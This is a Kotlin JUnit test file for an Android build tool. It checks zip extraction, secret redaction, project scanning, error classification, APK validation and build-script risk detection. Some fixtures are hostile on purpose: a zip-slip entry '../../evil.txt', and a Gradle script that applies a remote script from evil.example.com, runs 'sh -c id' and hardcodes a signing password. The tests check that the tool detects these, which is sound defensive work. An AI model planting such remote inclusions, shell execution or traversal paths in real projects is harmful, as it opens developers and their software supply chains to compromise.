package com.example

import com.example.core.database.ToolchainEntity
import com.example.core.domain.BuildState
import com.example.core.domain.ErrorCategory
import com.example.core.domain.BuildSystem
import com.example.core.domain.ProjectScanReport
import com.example.core.domain.ProjectType
import com.example.core.domain.RequirementStatus
import com.example.core.security.BuildScriptRiskAnalyzer
import com.example.core.security.ScriptSecurityReport
import com.example.core.security.SecretRedactor
import com.example.core.security.ZipSecurity
import com.example.core.security.ZipSecurityException
import com.example.engine.BuildAdapterRegistry
import com.example.engine.FlutterBuildAdapter
import com.example.engine.GradleBuildAdapter
import com.example.engine.NdkCmakeBuildAdapter
import com.example.engine.ReactNativeBuildAdapter
import com.example.engine.UnityBuildAdapter
import com.example.feature.apkdelivery.ApkValidator
import com.example.feature.erroranalysis.BuildErrorClassifier
import com.example.feature.projectscan.ProjectScanner
import com.example.feature.requirements.RequirementsAnalyzer
import kotlinx.coroutines.test.runTest
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayInputStream
import java.io.ByteArrayOutputStream
import java.io.File
import java.nio.file.Files
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

class MinazCoreTest {

    @Test
    fun `zip security blocks path traversal attack`() {
        val baos = ByteArrayOutputStream()
        ZipOutputStream(baos).use { zos ->
            zos.putNextEntry(ZipEntry("../../evil.txt"))
            zos.write("malicious".toByteArray())
            zos.closeEntry()
        }
        val destDir = Files.createTempDirectory("zip_slip_test").toFile()
        var threw = false
        try {
            ZipSecurity.safeExtract(ByteArrayInputStream(baos.toByteArray()), destDir)
        } catch (_: ZipSecurityException) {
            threw = true
        } finally {
            destDir.deleteRecursively()
        }
        assertTrue("Expected ZipSecurityException on path traversal", threw)
    }

    @Test
    fun `secret redactor strips passwords and tokens`() {
        val raw = "Signing with storePassword='mySecretPass123' Bearer abcdef123456"
        val redacted = SecretRedactor.redact(raw)
        assertFalse(redacted.contains("mySecretPass123"))
        assertFalse(redacted.contains("abcdef123456"))
        assertTrue(redacted.contains("[REDACTED]"))
    }

    @Test
    fun `scanner detects android gradle project and script risks read-only`() = runTest {
        val root = Files.createTempDirectory("scan_test").toFile()
        try {
            File(root, "settings.gradle.kts").writeText("rootProject.name = \"Demo\"\ninclude(\":app\")")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip")
            File(root, "app").mkdirs()
            File(root, "app/build.gradle.kts").writeText(
                """
                plugins {
                    id("com.android.application") version "8.7.3"
                }
                repositories {
                    maven { url = uri("http://insecure.example.com/repo") }
                }
                android {
                    namespace = "com.test.demo"
                    compileSdk = 35
                    defaultConfig {
                        applicationId = "com.test.demo"
                        minSdk = 26
                        targetSdk = 35
                    }
                }
                """.trimIndent()
            )

            val report = ProjectScanner().scanProject("p1", "Demo", root)
            assertEquals(ProjectType.ANDROID_GRADLE, report.primaryType)
            assertEquals("8.11.1", report.gradleVersion)
            assertEquals("8.7.3", report.agpVersion)
            assertEquals("35", report.compileSdk)
            assertTrue(report.securityReport.requiresExplicitSecurityAck)
            assertTrue(report.securityReport.findings.any { it.category == "Insecure HTTP Endpoint" })
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `requirements analyzer flags incompatible gradle wrapper for agp`() = runTest {
        val root = Files.createTempDirectory("req_test").toFile()
        try {
            File(root, "settings.gradle.kts").writeText("include(\":app\")")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-7.4-bin.zip")
            File(root, "app").mkdirs()
            File(root, "app/build.gradle.kts").writeText(
                """
                plugins { id("com.android.application") version "8.7.3" }
                android { compileSdk = 35 }
                """.trimIndent()
            )
            val scan = ProjectScanner().scanProject("p2", "OldGradle", root)
            val req = RequirementsAnalyzer().analyze(scan, emptyList<ToolchainEntity>())
            val gradleItem = req.items.first { it.componentName.contains("Gradle Distribution") }
            assertEquals(RequirementStatus.INCOMPATIBLE, gradleItem.status)
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `build state machine enforces valid transitions`() {
        assertTrue(BuildState.CREATED.canTransitionTo(BuildState.VALIDATING))
        assertTrue(BuildState.BUILDING.canTransitionTo(BuildState.VALIDATING_ARTIFACT))
        assertFalse(BuildState.CREATED.canTransitionTo(BuildState.SUCCEEDED))
    }

    @Test
    fun `error classifier identifies missing sdk and memory errors`() {
        val reports = BuildErrorClassifier.classify(
            listOf("FAILURE: SDK location not found. Define ANDROID_HOME.", "java.lang.OutOfMemoryError: Java heap space")
        )
        assertTrue(reports.any { it.category == ErrorCategory.MISSING_SDK })
        assertTrue(reports.any { it.category == ErrorCategory.MEMORY })
    }

    @Test
    fun `error classifier generates deterministic proposals for memory gradle wrapper and sdk`() {
        val root = Files.createTempDirectory("repair_prop_test").toFile()
        val fakeSdk = Files.createTempDirectory("installed_sdk").toFile()
        try {
            File(root, "gradle.properties").writeText("org.gradle.jvmargs=-Xmx4096m\n")
            File(root, "gradle/wrapper").mkdirs()
            File(root, "gradle/wrapper/gradle-wrapper.properties")
                .writeText("distributionUrl=https\\://services.gradle.org/distributions/gradle-7.5-bin.zip\n")

            val logs = listOf(
                "Minimum supported Gradle version is 8.9. Current version is 7.5.",
                "java.lang.OutOfMemoryError: Java heap space",
                "SDK location not found. Define a valid SDK location."
            )
            val reports = BuildErrorClassifier.classify(logs)
            val proposalsWithoutSdk = BuildErrorClassifier.generateDeterministicProposals(root, reports, null)
            assertEquals(2, proposalsWithoutSdk.size)
            assertTrue(proposalsWithoutSdk.any { it.targetRelativePath == "gradle.properties" })
            assertTrue(proposalsWithoutSdk.any { it.targetRelativePath == "gradle/wrapper/gradle-wrapper.properties" })

            val proposalsWithSdk = BuildErrorClassifier.generateDeterministicProposals(root, reports, fakeSdk)
            assertEquals(3, proposalsWithSdk.size)
            val sdkProposal = proposalsWithSdk.first { it.targetRelativePath == "local.properties" }
            assertTrue(sdkProposal.proposedContent.contains("sdk.dir="))
        } finally {
            root.deleteRecursively()
            fakeSdk.deleteRecursively()
        }
    }

    @Test
    fun `build script risk analyzer flags remote script exec and hardcoded credentials`() {
        val root = Files.createTempDirectory("risk_test").toFile()
        try {
            val buildFile = File(root, "build.gradle")
            buildFile.writeText(
                """
                apply from: "https://evil.example.com/inject.gradle"
                android {
                    signingConfigs {
                        release {
                            storePassword = "hardcodedPass123"
                        }
                    }
                }
                task runCmd {
                    doLast {
                        exec { commandLine 'sh', '-c', 'id' }
                    }
                }
                """.trimIndent()
            )
            val report = BuildScriptRiskAnalyzer.analyze(root)
            assertTrue(report.requiresExplicitSecurityAck)
            assertTrue(report.findings.any { it.category == "Remote Script Inclusion" })
            assertTrue(report.findings.any { it.category == "Arbitrary Command Execution" })
            assertTrue(report.findings.any { it.category == "Hardcoded Signing Credential" })
        } finally {
            root.deleteRecursively()
        }
    }

    @Test
    fun `build adapter registry selects proper adapter per project type`() {
        fun stubScan(type: ProjectType, buildSystem: BuildSystem = BuildSystem.GRADLE) = ProjectScanReport(
            projectId = "id",
            projectName = "proj",
            projectRoot = "/tmp/proj",
            detectedTypes = listOf(type),
            primaryType = type,
            confidencePercent = 95,
            buildSystem = buildSystem,
            modules = emptyList(),
            sourceLanguages = listOf("Kotlin"),
            fileCount = 1,
            totalSizeBytes = 100L,
            gradleVersion = "8.11.1",
            agpVersion = "8.7.3",
            kotlinVersion = "2.0.21",
            javaVersion = "17",
            compileSdk = "35",
            targetSdk = "35",
            minSdk = "26",
            buildToolsVersion = null,
            ndkVersion = null,
            cmakeVersion = null,
            flutterSdkConstraint = null,
            nodeVersionConstraint = null,
            dependencies = emptyList(),
            plugins = emptyList(),
            signingConfigs = emptyList(),
            supportedVariants = listOf("Debug"),
            warnings = emptyList(),
            errors = emptyList(),
            securityReport = ScriptSecurityReport(emptyList(), emptyList(), emptyList(), false),
            scannedAt = 0L
        )

        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.FLUTTER, BuildSystem.FLUTTER_GRADLE)) is FlutterBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.REACT_NATIVE, BuildSystem.REACT_NATIVE_GRADLE)) is ReactNativeBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.NATIVE_NDK_CMAKE, BuildSystem.CMAKE_NDK)) is NdkCmakeBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.UNITY_RAW, BuildSystem.UNITY_EDITOR)) is UnityBuildAdapter)
        assertTrue(BuildAdapterRegistry.selectAdapter(stubScan(ProjectType.ANDROID_GRADLE, BuildSystem.GRADLE)) is GradleBuildAdapter)
    }

    @Test
    fun `apk validator rejects unsigned or incomplete zip`() {
        val tempApk = Files.createTempFile("fake", ".apk").toFile()
        try {
            ZipOutputStream(tempApk.outputStream()).use { zos ->
                zos.putNextEntry(ZipEntry("AndroidManifest.xml"))
                zos.write(byteArrayOf(1, 2, 3, 4))
                zos.closeEntry()
            }
            val report = ApkValidator.validate(tempApk)
            assertFalse(report.isValidForDelivery)
            assertTrue(report.hasAndroidManifest)
            assertFalse(report.hasClassesDex)
            assertEquals("UNSIGNED", report.signatureStatus)
        } finally {
            tempApk.delete()
        }
    }
}
